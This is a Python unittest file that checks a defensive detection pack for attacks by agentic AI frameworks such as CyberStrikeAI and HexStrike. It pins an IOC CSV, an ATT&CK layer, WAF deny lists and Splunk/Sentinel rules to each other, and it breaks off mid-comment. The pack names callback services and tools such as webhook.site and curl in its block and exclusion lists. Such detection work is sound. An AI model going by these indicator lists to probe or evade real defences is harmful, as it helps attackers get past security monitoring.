"""Consistency tests for the agentic-AI-attacks section.

The section is three artifacts that describe the same facts and would drift apart silently: the IOC
CSV, the ATT&CK Navigator layer, and the technique table in the reference doc. These tests pin them to
each other, and pin what can be pinned in the rule, hunt and lookup files without running them. They
are stdlib unittest, like the rest of the repo, and need no network: the ATT&CK catalogue the pack is
built against is vendored as a list of IDs, names and tactics (attack-enterprise-20.1.tsv beside this
file), so a technique ID is checked against it rather than for its shape only.
"""
import urllib.parse
import csv
import json
import os
import pathlib
import re
import sys
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "scripts"))

import grade_golden_output as grader  # noqa: E402

DOC = ROOT / "splunk-sentinel-query-builder" / "references" / "agentic-ai-attacks.md"
ASSETS = ROOT / "examples" / "agentic-ai-attacks"
IOCS = ASSETS / "iocs.csv"
LAYER = ASSETS / "attack-navigator-layer.json"
WAF = ASSETS / "waf"
WAF_PLATFORM_FILES = ("f5-data-groups.tmsh", "akamai-custom-rules.json")

ATTACK_CATALOGUE = pathlib.Path(__file__).resolve().parent / "attack-enterprise-20.1.tsv"
CONF_FILES = ("splunk-savedsearches.conf", "splunk-hunting.conf", "splunk-morpheus-native.conf")
QUERY_FILES = CONF_FILES + ("sentinel-rules.yaml", "hunting.kql")

TECHNIQUE_ID = re.compile(r"T\d{4}(?:\.\d{3})?")
IPV4 = re.compile(r"(?:\d{1,3}\.){3}\d{1,3}")
PLACEHOLDER_ACTIONS = ("<", "YOUR_")
DETECTION_ID = r"[RH](?:-[A-Z])?-AGT-\d{3}(?:-M)?"


def attack_catalogue():
    """{technique ID: (name, set of tactics, status)} for ATT&CK Enterprise 20.1. Status is live,
    deprecated, or revoked-by the ID that replaced it."""
    out = {}
    for line in ATTACK_CATALOGUE.read_text().splitlines():
        if line.startswith("#"):
            continue
        tid, name, tactics, status = line.split("\t")
        out[tid] = (name, set(tactics.split(", ")) if tactics else set(), status)
    return out


def doc_technique_rows():
    """The cells of every row of the reference doc's technique table: ID, Name, Tactic, Frameworks,
    Example evidence, Source."""
    rows = []
    for line in DOC.read_text().splitlines():
        cells = [c.strip() for c in line.split("|")]
        if len(cells) == 8 and TECHNIQUE_ID.fullmatch(cells[1]):
            rows.append(cells[1:7])
    return rows


def read_asset(name):
    return (ASSETS / name).read_text()


# ----------------------------------------------------------------------------- Splunk parsing
def conf_stanzas(text):
    """[(name, {key: value})]. A value continues while its line ends in a backslash."""
    out, name, keys, key, cont = [], None, {}, None, False
    for line in text.splitlines():
        if cont:
            keys[key] += "\n" + line
            cont = line.endswith("\\")
            continue
        m = re.match(r"^\[(.+)\]\s*$", line)
        if m:
            if name is not None:
                out.append((name, keys))
            name, keys = m.group(1), {}
            continue
        m = re.match(r"^([A-Za-z_.0-9]+)\s*=\s?(.*)$", line)
        if m and name is not None:
            key = m.group(1)
            keys[key] = m.group(2)
            cont = line.endswith("\\")
    if name is not None:
        out.append((name, keys))
    return out


def split_top(s, sep):
    """Split on sep outside double quotes, single quotes, () and []."""
    out, cur, depth, quote, i = [], "", 0, None, 0
    while i < len(s):
        c = s[i]
        if quote:
            cur += c
            if c == "\\" and i + 1 < len(s):
                cur += s[i + 1]
                i += 1
            elif c == quote:
                quote = None
        elif c in "\"'":
            quote = c
            cur += c
        elif c in "([":
            depth += 1
            cur += c
        elif c in ")]":
            depth -= 1
            cur += c
        elif c == sep and depth == 0:
            out.append(cur)
            cur = ""
        else:
            cur += c
        i += 1
    out.append(cur)
    return out


def spl_commands(search):
    """The commands of a search: split on pipes outside quotes and outside [subsearches]."""
    return [c.strip() for c in split_top(re.sub(r"\\\n", " ", search), "|") if c.strip()]


def unquote(s):
    return re.sub(r'"(?:\\.|[^"\\])*"', '""', s)


def splunk_searches():
    """(file, stanza name, keys) for every stanza in the three .conf files that carries a search."""
    for fname in CONF_FILES:
        for name, keys in conf_stanzas(read_asset(fname)):
            if "search" in keys:
                yield fname, name, keys


def kql_units():
    """(id, query without comment lines) for each hunt in hunting.kql and each Sentinel rule."""
    parts = re.split(r"^// --- (H-AGT-\d{3}) .*$", read_asset("hunting.kql"), flags=re.M)
    for i in range(1, len(parts), 2):
        yield parts[i], "\n".join(l for l in parts[i + 1].splitlines() if not l.lstrip().startswith("//"))
    for doc in re.split(r"^---$", read_asset("sentinel-rules.yaml"), flags=re.M):
        n = re.search(r"^name: (\S+)", doc, re.M)
        q = re.search(r"^query: \|\n(.*?)^entityMappings:", doc, re.S | re.M)
        if n and q:
            yield n.group(1), "\n".join(l for l in q.group(1).splitlines() if not l.lstrip().startswith("//"))


# ----------------------------------------------------------------------------- WAF log lines
WAF_LOG_LINES = ROOT / "scripts" / "tests" / "waf" / "waf-hunt-log-lines.txt"


def waf_hunt_readers():
    """H-AGT-073's two readings of a WAF log line, taken from the hunt files themselves:
    (platform, client pattern, rule pattern), in Python's syntax."""
    kql = read_asset("hunting.kql")
    unit = kql[kql.index("// --- H-AGT-073"):kql.index("// --- H-AGT-074")]
    spl = read_asset("splunk-hunting.conf")
    stanza = spl[spl.index("[H-AGT-073 "):spl.index("[H-AGT-074 ")]

    def py(rx):
        return rx.replace("(?<", "(?P<")
    return [
        ("sentinel", re.search(r'Token = extract\(@"([^"]*)", 1, Line\)', unit).group(1),
         re.search(r'Rules = extract_all\(@"([^"]*)", Line\)', unit).group(1)),
        ("splunk", py(re.search(r'\| rex "([^"]*\(\?<client_token>[^"]*)"', stanza).group(1)),
         py(re.search(r'\| rex max_match=0 "([^"]*)"', stanza).group(1))),
    ]


def waf_hunt_clients(lines, client_rx, rule_rx):
    """client -> rule numbers, read as H-AGT-073 reads them: the first client token on the line, its
    port dropped when the token holds exactly one colon, and every rule number on the line. The
    port rule is pinned in both hunt files by TwinHuntTests."""
    out = {}
    for line in lines:
        m = re.search(client_rx, line)
        if m:
            token = m.group(1)
            client = token.split(":")[0] if token.count(":") == 1 else token
            out.setdefault(client, set()).update(re.findall(rule_rx, line))
    return out


def waf_hunt_log_sections():
    """(engine, prober, writer, lines) for each section of waf-hunt-log-lines.txt."""
    sections = []
    for line in WAF_LOG_LINES.read_text().splitlines():
        m = re.fullmatch(r"## (\S+) prober=(\S+) writer=(\S+)", line)
        if m:
            sections.append((m.group(1), m.group(2), m.group(3), []))
        elif sections and line.strip() and not line.startswith("#"):
            sections[-1][3].append(line)
    return sections


def doc_technique_ids():
    """Every technique ID in the reference doc's technique table (the table whose header starts with Technique)."""
    ids = set()
    in_table = False
    for line in DOC.read_text().splitlines():
        if line.startswith("| Technique"):
            in_table = True
            continue
        if in_table:
            if not line.startswith("|"):
                in_table = False
                continue
            cell = line.split("|")[1].strip()
            m = TECHNIQUE_ID.fullmatch(cell.strip("`"))
            if m:
                ids.add(m.group(0))
    return ids


class IocCsvTests(unittest.TestCase):
    def setUp(self):
        with open(IOCS, newline="") as fh:
            self.rows = list(csv.DictReader(fh))

    def test_columns_and_non_empty(self):
        self.assertEqual(list(self.rows[0].keys()),
                         ["type", "value", "framework", "context", "source", "source_url", "confidence", "action", "status"])
        self.assertGreater(len(self.rows), 100)

    def test_every_row_has_a_real_source(self):
        # R2/R3 of the threat-intel discipline: no indicator without a named source.
        for r in self.rows:
            self.assertTrue(r["source"].strip(), r)
            self.assertNotIn(r["source"].strip().lower(), ("unknown", "n/a", "general knowledge"), r)
            self.assertIn(r["confidence"], ("high", "medium", "low"), r)

    def test_value_shapes(self):
        for r in self.rows:
            v = r["value"]
            if r["type"] == "ipv4":
                self.assertTrue(IPV4.fullmatch(v) and all(int(o) < 256 for o in v.split(".")), v)
            elif r["type"] == "sha256":
                self.assertRegex(v, r"^[0-9a-f]{64}$")
            elif r["type"] == "md5":
                self.assertRegex(v, r"^[0-9a-f]{32}$")
            elif r["type"] == "domain":
                self.assertRegex(v, r"^[a-z0-9.-]+\.[a-z]+$")

    def test_no_duplicate_values(self):
        values = [r["value"] for r in self.rows]
        self.assertEqual(len(values), len(set(values)))

    def test_legitimate_services_are_never_marked_block(self):
        # LLM API hosts and public callback services are real services; a row for one must not say block.
        for r in self.rows:
            if r["type"] == "domain" and ("LEGIT" in r["context"] or "legitimate" in r["context"].lower()):
                self.assertNotIn("block", r["action"].lower(), r)

    def test_a_block_row_was_read_at_its_source(self):
        # A block action is what reaches the WAF deny lists and the F5 data group. 212.11.64.250
        # was marked block on a news search snippet alone (status reported-secondary) and sat on
        # the deny list until the second retrospective (R1-D1); it is now alert + retro-hunt.
        blocks = [r for r in self.rows if r["action"].startswith("block")]
        self.assertGreater(len(blocks), 40)
        for r in blocks:
            self.assertEqual(r["status"], "verified-in-source", r["value"])

    def test_ascii_only(self):
        self.assertTrue(all(b < 127 for b in IOCS.read_bytes()))


class ActionAdviceTests(unittest.TestCase):
    """An action is a sentence whose first word is the instruction ("block at the WAF (...)"), so
    advice to take the rows whose action IS `block` selects nothing. The README's porting steps
    said that, 260 lines above the paragraph that has it right."""

    def test_no_document_selects_block_rows_by_equality(self):
        with open(IOCS, newline="") as fh:
            actions = [r["action"] for r in csv.DictReader(fh)]
        self.assertNotIn("block", actions, "a bare `block` exists now, so equality selects a part of the rows")
        self.assertTrue(any(a.startswith("block") for a in actions))
        wrong = re.compile(r"`action`\s+(?:is|equals|=+)\s+`block`")
        self.assertRegex("rows whose `action` is\n   `block`", wrong)
        found = [str(p.relative_to(ROOT)) for p in ROOT.rglob("*.md") if wrong.search(p.read_text(encoding="utf-8"))]
        self.assertEqual(found, [])


class NavigatorLayerTests(unittest.TestCase):
    def setUp(self):
        self.layer = json.loads(LAYER.read_text())

    def test_layer_shape(self):
        self.assertEqual(self.layer["domain"], "enterprise-attack")
        self.assertEqual(self.layer["versions"]["attack"], "20")
        self.assertGreater(len(self.layer["techniques"]), 30)
        for t in self.layer["techniques"]:
            self.assertTrue(TECHNIQUE_ID.fullmatch(t["techniqueID"]), t)
            self.assertGreaterEqual(t["score"], 1)

    def test_layer_matches_the_doc_table(self):
        # The doc is what a reader sees; the layer is what Navigator loads. They must name the same set.
        self.assertEqual({t["techniqueID"] for t in self.layer["techniques"]}, doc_technique_ids())

    def test_v20_renames_are_used(self):
        # DLL Side-Loading (T1574.002) and Impair Defenses (T1562) do not exist in ATT&CK v20.
        ids = {t["techniqueID"] for t in self.layer["techniques"]}
        self.assertNotIn("T1574.002", ids)
        self.assertNotIn("T1562", ids)
        self.assertNotIn("T1562.001", ids)

    def test_layer_lists_each_technique_once_and_its_totals_agree(self):
        # The set comparison above passes a technique listed twice, and nothing summed the scores:
        # evidence_rows and the gradient's top were right only because the script that wrote the
        # layer computed them.
        ids = [t["techniqueID"] for t in self.layer["techniques"]]
        self.assertEqual(len(ids), len(set(ids)))
        scores = [t["score"] for t in self.layer["techniques"]]
        meta = {m["name"]: m["value"] for m in self.layer["metadata"]}
        self.assertEqual(int(meta["evidence_rows"]), sum(scores))
        self.assertEqual(self.layer["gradient"]["maxValue"], max(scores))

    def test_each_comment_is_its_table_row_and_no_score_exceeds_its_sources(self):
        # The comment is what Navigator shows on hover, and it is written from the row. A score
        # counts independent evidence, and an entry that only restates a report the row already
        # cites is not counted, so a score can be lower than the sources the row names (scores keep
        # their history) but never higher.
        rows = {r[0]: r for r in doc_technique_rows()}
        for t in self.layer["techniques"]:
            row = rows[t["techniqueID"]]
            self.assertEqual(t["comment"], f"Frameworks: {row[3]}. Sources: {row[5]}.", t["techniqueID"])
            self.assertLessEqual(t["score"], len(row[5].split("; ")), t["techniqueID"])

    def test_doc_table_rows_are_unique(self):
        ids = [r[0] for r in doc_technique_rows()]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertEqual(len(ids), len(self.layer["techniques"]))

    def test_every_technique_is_live_in_attack_20_1_with_its_name_and_tactic(self):
        # The layer says it is built against ATT&CK 20 and was checked against 20.1. A revoked or
        # deprecated ID, a name that is not the catalogue's, or a tactic the technique does not sit
        # under was caught only by whoever re-ran that check by hand.
        catalogue = attack_catalogue()
        for t in self.layer["techniques"]:
            self.assertEqual(catalogue.get(t["techniqueID"], ("", set(), "not in ATT&CK"))[2], "live", t["techniqueID"])
        for tid, name, tactic, *_ in doc_technique_rows():
            want_name, tactics, status = catalogue.get(tid, ("", set(), "not in ATT&CK"))
            self.assertEqual(status, "live", tid)
            self.assertEqual(name, want_name, tid)
            self.assertIn(tactic, tactics, f"{tid} is not under {tactic} in ATT&CK 20.1")

    def test_a_sentinel_rule_names_a_tactic_for_each_of_its_techniques(self):
        # Microsoft's page on this format (sentinel/isv/sentinel-analytic-rules-creation, read
        # 2027-01-02): "Each technique must belong to at least one of the listed tactics." Four rules
        # broke that. Sentinel keeps one Defense Evasion tactic where ATT&CK 20 has Stealth and
        # Defense Impairment.
        sentinel_name = {"Stealth": "DefenseEvasion", "Defense Impairment": "DefenseEvasion",
                         "Command and Control": "CommandAndControl"}
        catalogue = attack_catalogue()
        pairs, wrong = 0, []
        for doc in re.split(r"^---$", read_asset("sentinel-rules.yaml"), flags=re.M):
            name = re.search(r"^name: (\S+)", doc, re.M)
            if not name:
                continue
            tactics, techniques = (
                re.findall(r"^- (\S+)$", re.search(rf"^{key}:\n((?:- \S+\n)+)", doc, re.M).group(1), re.M)
                for key in ("tactics", "relevantTechniques"))
            for tid in techniques:
                own = {sentinel_name.get(t, t.replace(" ", "")) for t in catalogue[tid][1]}
                pairs += 1
                if not own & set(tactics):
                    wrong.append(f"{name.group(1)}: {tid} is under {sorted(own)}")
        self.assertEqual(wrong, [])
        self.assertGreater(pairs, 50)


class ReferenceDocTests(unittest.TestCase):
    def test_doc_names_every_framework_and_the_assets(self):
        text = DOC.read_text()
        for name in ("ARTEX", "CAIRN", "CyberStrikeAI", "PentAGI", "STRIX", "HexStrike"):
            self.assertIn(name, text)
        # A link, not a mention: the reference gained a backticked `splunk-hunting.conf` in its
        # 2026-11-28 section, and the substring test then passed with the link deleted.
        for asset in ("iocs.csv", "attack-navigator-layer.json", "splunk-savedsearches.conf", "sentinel-rules.yaml", "hunting.kql",
                      "splunk-hunting.conf", "waf/README.md"):
            self.assertIn(f"](../../examples/agentic-ai-attacks/{asset})", text, asset)

    def test_user_agent_list_in_the_doc_is_exactly_ioc_rows(self):
        # The skill loads only this doc at runtime, not iocs.csv, so the list is what a model can
        # put in a query. A value here that is not an IOC row is an invented indicator.
        text = DOC.read_text().replace("\r\n", "\n")
        block = text.split("IOC file):\n\n", 1)[1].split("\n\n", 1)[0]
        listed = re.findall(r"`([^`]+)`", block)
        with open(IOCS, newline="") as fh:
            ioc_uas = {r["value"]: r["framework"] for r in csv.DictReader(fh) if r["type"] == "user_agent"}
        self.assertGreaterEqual(len(listed), 8)
        for line in block.splitlines():
            framework = line[2:].split(":", 1)[0]
            for value in re.findall(r"`([^`]+)`", line):
                self.assertEqual(ioc_uas.get(value), framework, value)
        self.assertNotIn("- CAIRN:", block)

    def test_canary_values_in_the_doc_are_exactly_ioc_rows(self):
        # Same reason as the user-agent list: the doc is what a model can put in a query.
        text = DOC.read_text().replace("\r\n", "\n")
        block = text.split("not the literal value:\n\n", 1)[1].split("\n\n", 1)[0]
        listed = re.findall(r"`([^`]+)`", block)
        with open(IOCS, newline="") as fh:
            canaries = {r["value"] for r in csv.DictReader(fh) if r["type"] == "canary_string"}
        self.assertGreaterEqual(len(listed), 6)
        for value in listed:
            self.assertIn(value, canaries)

    def test_entra_operation_names_in_the_doc_are_those_of_the_rule(self):
        # The doc tells a model which AuditLogs operations to match; the Sentinel rule is what ships.
        text = DOC.read_text().replace("\r\n", "\n")
        block = text.split("behavior matches (R-B-AGT-008):\n\n", 1)[1].split("\n\n", 1)[0]
        listed = set(re.findall(r"`([^`]+)`", block))
        rules = (ASSETS / "sentinel-rules.yaml").read_text()
        ops = re.search(r"let ops = dynamic\(\[(.*?)\]\);", rules, re.S).group(1)
        self.assertEqual(listed, set(re.findall(r'"([^"]+)"', ops)))
        # One entry is the ending of a longer name, so an equality test against the list matches nothing.
        self.assertNotIn("OperationName in (ops)", rules)

    def test_doc_technique_table_is_non_trivial(self):
        self.assertGreater(len(doc_technique_ids()), 30)


class WafRulePackTests(unittest.TestCase):
    """The WAF pack restates indicators from iocs.csv in three vendors' syntax; pin the copies to the source."""

    def setUp(self):
        with open(IOCS, newline="") as fh:
            self.rows = list(csv.DictReader(fh))
        self.ua_block = (WAF / "ua-block.txt").read_text().split("\n")[:-1]
        self.ua_alert = (WAF / "ua-alert.txt").read_text().split("\n")[:-1]
        self.blocklist = (WAF / "blocklist-ipv4.txt").read_text().split()

    def test_blocklist_is_exactly_the_block_action_ipv4_rows(self):
        # An address the IOC file marks hunt, alert or do-NOT-block must never reach a deny list.
        expected = {r["value"] for r in self.rows if r["type"] == "ipv4" and r["action"].startswith("block")}
        self.assertEqual(len(self.blocklist), len(set(self.blocklist)))
        self.assertEqual(set(self.blocklist), expected)

    def test_f5_ip_data_group_matches_the_blocklist(self):
        line = next(l for l in (WAF / "f5-data-groups.tmsh").read_text().splitlines()
                    if l.startswith("create ltm data-group internal agt_ip_block "))
        self.assertEqual(set(re.findall(r"((?:\d{1,3}\.){3}\d{1,3})/32", line)), set(self.blocklist))

    def test_every_inbound_user_agent_indicator_is_covered(self):
        inbound = [r["value"] for r in self.rows
                   if r["type"] == "user_agent" and r["action"].startswith("alert on inbound")]
        self.assertGreater(len(inbound), 10)
        for value in inbound:
            self.assertTrue(any(s in value.lower() for s in self.ua_block + self.ua_alert), value)

    def test_user_agent_substrings_are_lower_case_and_match_an_indicator(self):
        # A substring matching no indicator is an invented fingerprint.
        values = [r["value"].lower() for r in self.rows if r["type"] == "user_agent"]
        for s in self.ua_block + self.ua_alert:
            self.assertEqual(s, s.lower())
            self.assertGreaterEqual(len(s), 8, s)
            self.assertTrue(any(s in v for v in values), s)

    def test_low_confidence_user_agents_are_not_on_the_deny_list(self):
        for r in self.rows:
            if r["type"] == "user_agent" and (r["confidence"] == "low" or "never block" in r["action"]):
                self.assertFalse(any(s in r["value"].lower() for s in self.ua_block), r["value"])

    def test_each_platform_file_carries_every_user_agent_substring(self):
        for name in WAF_PLATFORM_FILES:
            text = (WAF / name).read_text()
            for s in self.ua_block + self.ua_alert:
                self.assertIn(s, text, f"{name} is missing {s!r}")

    def test_akamai_file_is_json_with_named_rules(self):
        doc = json.loads((WAF / "akamai-custom-rules.json").read_text())
        for entry in doc["customRules"]:
            self.assertIn(entry["action"], ("alert", "deny"))
            self.assertRegex(entry["rule"]["name"], r"^W-AGT-\d{3}")
            self.assertTrue(entry["rule"]["conditions"])
        for entry in doc["ratePolicies"]:
            # A rate threshold copied from someone else's traffic must not ship as a deny.
            self.assertEqual(entry["action"], "alert")

    # A place the README's Where column names, and the Akamai conditions that read it: a condition
    # type, and the header for a header condition. An upload's file name has none.
    AKAMAI_READS = {
        "user-agent header": [("requestHeaderMatch", "User-Agent")], "authorization": [("requestHeaderMatch", "Authorization")],
        "cookies": [("cookieMatch", None), ("requestHeaderMatch", "Cookie")], "header": [("requestHeaderMatch", None)],
        "request headers": [("requestHeaderMatch", None)], "request headers for the host marker": [("requestHeaderMatch", "*")],
        "request method": [("requestMethodMatch", None)], "path": [("pathMatch", None), ("filenameMatch", None)],
        "query": [("uriQueryMatch", None)], "url": [("uriQueryMatch", None)], "body": [("argsPostMatch", None)],
        "form body": [("argsPostMatch", None)], "sign-up, login and recovery bodies": [("argsPostMatch", None)],
        "multipart body": [], "upload filename": [], "client address": [("ipMatch", None), ("clientListMatch", None)],
    }

    def test_the_where_column_says_what_the_akamai_file_does_not_read(self):
        # REGRESSION: the column named cookies, form bodies and uploads for rules whose Akamai copy
        # reads none of them, so a reader on Akamai took an unsigned token in a cookie for refused.
        conditions = {}
        for entry in json.loads((WAF / "akamai-custom-rules.json").read_text())["customRules"]:
            conditions.setdefault(entry["rule"]["name"][:9], []).extend(entry["rule"]["conditions"])
        compared = 0
        for line in (WAF / "README.md").read_text().splitlines():
            cells = [c.strip() for c in re.split(r"(?<!\\)\|", line)[1:-1]]
            if len(cells) != 5 or not cells[0].startswith("W-AGT-"):
                continue
            compared += 1
            where, _, note = cells[2].lower().partition(" (")
            places = [where] if where in self.AKAMAI_READS else re.split(r"[,;] ", where)
            # The second shape shares its id with the first and has no copy on Akamai.
            own = [] if "second shape" in cells[0] else conditions.get(cells[0][:9], [])
            missing = [p for p in places if not any(c["type"] == kind and name in (None, c.get("name"))
                                                    for kind, name in self.AKAMAI_READS[p] for c in own)]
            if own or not missing:
                expected = "not on akamai: " + ", ".join(missing) + ")" if missing else ""
                self.assertEqual(note, expected, f"{cells[0]}: {cells[2]}")
            else:   # what stands in for the rule may follow
                self.assertRegex(note, r"^no rule on akamai(: .+)?\)$", f"{cells[0]}: {cells[2]}")
        self.assertGreater(compared, 15)

    def test_no_legitimate_service_or_do_not_block_indicator_in_a_rule_file(self):
        forbidden = [r["value"] for r in self.rows
                     if r["type"] in ("ipv4", "ipv6", "domain", "ja4") and not r["action"].startswith("block")]
        forbidden += ["webhook.site", "kiota-dotnet", "python-requests", "curl/"]
        for path in WAF.iterdir():
            if path.suffix == ".md":
                continue
            text = path.read_text().lower()
            for value in forbidden:
                self.assertNotIn(value.lower(), text, f"{path.name} contains {value}")

    def test_every_rule_id_in_a_rule_file_is_documented(self):
        readme = (WAF / "README.md").read_text()
        for path in WAF.iterdir():
            if path.suffix in (".tcl", ".conf", ".json"):
                for rule in set(re.findall(r"W-AGT-\d{3}", path.read_text())):
                    self.assertIn(rule, readme, f"{path.name}: {rule} is not in README.md")

    def test_ascii_only(self):
        for path in WAF.iterdir():
            self.assertTrue(all(b < 127 for b in path.read_bytes()), path.name)


class DetectionAssetTests(unittest.TestCase):
    """The Splunk rules, Sentinel rules and hunts are five files nothing executes. These tests
    cannot run a query; they pin the things that can be pinned without one: identifiers are unique,
    every Sentinel table is one the catalogue vouches for, a rule shipped on both platforms matches
    the same operations on each, and the reference names what ships."""

    CATALOG = ROOT / "splunk-sentinel-query-builder" / "references" / "sentinel-table-catalog.md"
    RULE_ID = re.compile(r"\b[RH](?:-[A-Z])?-AGT-\d{3}\b")

    @classmethod
    def setUpClass(cls):
        cls.splunk = (ASSETS / "splunk-savedsearches.conf").read_text()
        cls.sentinel = (ASSETS / "sentinel-rules.yaml").read_text()
        cls.hunts = (ASSETS / "hunting.kql").read_text()
        cls.splunk_hunts = (ASSETS / "splunk-hunting.conf").read_text()
        cls.doc = DOC.read_text()
        # The validator's registry pattern (validate-skill-pack.ps1): a table name may carry a digit,
        # W3CIISLog among them, and [A-Za-z_]+ left every such table out of the registry.
        cls.tables = set(re.findall(r"^\| `([A-Za-z_][A-Za-z0-9_]*)` \|", cls.CATALOG.read_text(), re.M))

    def test_sentinel_rule_ids_and_names_are_unique(self):
        ids = re.findall(r"^id: (\S+)$", self.sentinel, re.M)
        names = re.findall(r"^name: (\S+) ", self.sentinel, re.M)
        self.assertGreater(len(ids), 20)
        self.assertEqual(len(ids), len(set(ids)))
        self.assertEqual(len(names), len(ids))
        self.assertEqual(len(names), len(set(names)))
        for name in names:
            self.assertRegex(name, r"^R-[A-Z]-AGT-\d{3}$")

    def test_splunk_stanzas_and_hunt_headers_are_unique(self):
        stanzas = re.findall(r"^\[(R-[A-Z]-AGT-\d{3}) ", self.splunk, re.M)
        hunts = re.findall(r"^// --- (H-AGT-\d{3}) ", self.hunts, re.M)
        self.assertGreater(len(stanzas), 30)
        self.assertGreater(len(hunts), 20)
        self.assertEqual(len(stanzas), len(set(stanzas)))
        self.assertEqual(len(hunts), len(set(hunts)))

    def test_every_sentinel_rule_has_a_splunk_rule_of_the_same_id(self):
        splunk = set(re.findall(r"^\[(R-[A-Z]-AGT-\d{3}) ", self.splunk, re.M))
        for name in re.findall(r"^name: (\S+) ", self.sentinel, re.M):
            self.assertIn(name, splunk)

    def test_every_table_a_query_reads_is_in_the_catalogue(self):
        # Read with the golden-prompt grader's own table reader, statement by statement: the
        # source of each statement, let values, and union and join operands, wherever the line
        # breaks fall. A position regex read here before could not see a table written on the
        # union's own line (union AWSCloudtrail, AWSCloudTrail). KQL names are case-sensitive,
        # and a wrong one fails the query (or, inside union isfuzzy=true, drops that leg).
        seen = set()
        for uid, body in kql_units():
            for name in grader.kql_tables(body):
                seen.add(name)
                self.assertIn(name, self.tables, f"{uid}: {name} is read by a query but is not in sentinel-table-catalog.md")
        self.assertGreater(len(seen), 10)

    def test_the_table_registry_reads_a_name_with_a_digit(self):
        # P2V-3: the registry was read with [A-Za-z_]+, so the catalogued W3CIISLog was left out of
        # it, and a hunt reading that real table would fail as uncatalogued.
        self.assertIn("W3CIISLog", self.tables)

    def test_every_kql_hunt_bounds_time_for_each_table_it_reads(self):
        # QUERY_SKILL_PLAN.md recorded this as checked once by hand on 2026-11-21, 23 hunts ago.
        # Per source, not per hunt: a union leg that lost its bound reads all retention while the
        # other legs keep the hunt looking bounded. A hunt led by a parser or a placeholder is
        # bounded through the parser's starttime argument.
        #
        # The tables are the ones grader.kql_tables reads, the reader the catalogue test uses, and
        # each place a table name stands is a leg running to the next one. A position regex read
        # here before saw a table only at the start of a line and only without a digit, so a union
        # leg written on the previous operand's line was never checked (second retrospective, P2V-2).
        # A name followed by ( = . or : is a function, an assignment, a column path or a typed
        # parameter, not a read. A table name inside a string can only split a leg, never hide one.
        bound = re.compile(r"\bTimeGenerated\s*(?:>=?|between\b)|\bstarttime\s*=\s*ago\(")
        hunts = [(uid, body) for uid, body in kql_units() if uid.startswith("H-")]
        self.assertGreater(len(hunts), 30)
        legs = 0
        for uid, body in hunts:
            sources = sorted(
                (m.start(), name)
                for name in grader.kql_tables(body) if name in self.tables
                for m in re.finditer(r"(?<![\w.])" + re.escape(name) + r"\b(?![ \t]*[(=.:])", body))
            if not sources:
                self.assertRegex(body, bound, uid)
            for i, (start, name) in enumerate(sources):
                legs += 1
                end = sources[i + 1][0] if i + 1 < len(sources) else len(body)
                self.assertRegex(body[start:end], bound, f"{uid}: {name} is read with no time bound")
        self.assertGreater(legs, 70)

    def test_azure_operations_are_the_same_on_both_platforms(self):
        # R-D-AGT-023 is one rule written twice. The operation names come from Microsoft's
        # resource provider reference; the two copies must not drift.
        pattern = re.compile(r"microsoft\.[a-z]+/[a-z/]+/(?:action|write)", re.I)
        stanza = self.splunk[self.splunk.index("[R-D-AGT-023 "):self.splunk.index("[R-D-AGT-024 ")]
        search = stanza[stanza.index("search = "):]
        start = self.sentinel.index("name: R-D-AGT-023 ")
        rule = self.sentinel[start:self.sentinel.index("entityMappings:", start)]
        query = rule[rule.index("query: |"):]
        splunk_ops = {m.lower() for m in pattern.findall(search)}
        sentinel_ops = {m.lower() for m in pattern.findall(query)}
        self.assertEqual(len(splunk_ops), 10)
        self.assertEqual(splunk_ops, sentinel_ops)

    def test_the_reference_names_every_detection_added_since_the_first_set(self):
        # The first twenty rules predate this test and the reference describes them in prose.
        # From 021 (rules) and 023 (hunts) on, a detection the reference does not name is one the
        # query-builder skill cannot point anyone to.
        shipped = set(self.RULE_ID.findall(self.splunk)) | set(self.RULE_ID.findall(self.sentinel)) | \
            set(re.findall(r"^// --- (H-AGT-\d{3}) ", self.hunts, re.M))
        for rule in sorted(shipped):
            number = int(rule[-3:])
            if (rule.startswith("H-") and number >= 23) or (rule.startswith("R-") and number >= 21):
                self.assertIn(rule, self.doc, rule)

    def test_splunk_hunts_are_the_sentinel_hunts_of_the_same_number(self):
        # splunk-hunting.conf is the Splunk side of hunting.kql from H-AGT-032 on. H-AGT-045
        # reads a published list with externaldata, which has no Splunk equivalent, and is the
        # one hunt allowed to exist on one platform only.
        sentinel = {h for h in re.findall(r"^// --- (H-AGT-\d{3}) ", self.hunts, re.M) if int(h[-3:]) >= 32}
        splunk = re.findall(r"^\[(H-AGT-\d{3}) - ", self.splunk_hunts, re.M)
        self.assertEqual(len(splunk), len(set(splunk)))
        self.assertGreater(len(splunk), 10)
        self.assertEqual(set(splunk), sentinel - {"H-AGT-045"})

    def test_splunk_hunts_are_unscheduled_bounded_and_write_nothing(self):
        # A hunt returns rows for a person to read. One that is scheduled, or that collects into
        # the risk index, is a rule nobody tuned; one with no time range searches all time.
        stanzas = re.split(r"^(?=\[H-AGT-\d{3} )", self.splunk_hunts, flags=re.M)[1:]
        self.assertGreater(len(stanzas), 10)
        for stanza in stanzas:
            name = stanza.splitlines()[0]
            self.assertRegex(stanza, r"(?m)^enableSched\s*= 0$", name)
            self.assertRegex(stanza, r"(?m)^dispatch\.earliest_time\s*= -\d+d@d$", name)
            self.assertRegex(stanza, r"(?m)^description = .*ATT&CK T\d{4}", name)
            # A command that writes or sends. The list is from memory and was not checked against
            # Splunk's Search Reference (stash, summaryindex and sumindex as names for collect
            # included): a name here that is not a command costs nothing.
            self.assertNotRegex(stanza, r"\|\s*(?:collect|stash|summaryindex|sumindex|tscollect|mcollect|meventcollect|"
                                        r"outputlookup|outputcsv|sendalert|sendemail|delete|dump)\b", name)
            # Each setting once and no other: a second enableSched wins over the first, and an
            # alert action (action.email, alert.track) turns a hunt into a rule.
            keys = re.findall(r"(?m)^([A-Za-z][\w.]*)\s*=", stanza[:stanza.index("search = ") + 9])
            self.assertEqual(sorted(keys), ["description", "dispatch.earliest_time", "dispatch.latest_time", "enableSched", "search"], name)
            self.assertNotIn("<RISK_INDEX>", stanza, name)
            # Every continued line ends in a backslash, or the search is cut short there.
            search = stanza[stanza.index("search = "):].rstrip("\n").splitlines()
            for line in search[:-1]:
                self.assertTrue(line.endswith(" \\"), line[:80])
            self.assertFalse(search[-1].endswith("\\"), name)

    def test_no_saved_search_line_carries_two_dollar_signs(self):
        # REGRESSION: savedsearches.conf treats text between two dollar signs as a token to
        # substitute and a doubled one as an escape, so a regex ending in an escaped dollar and an
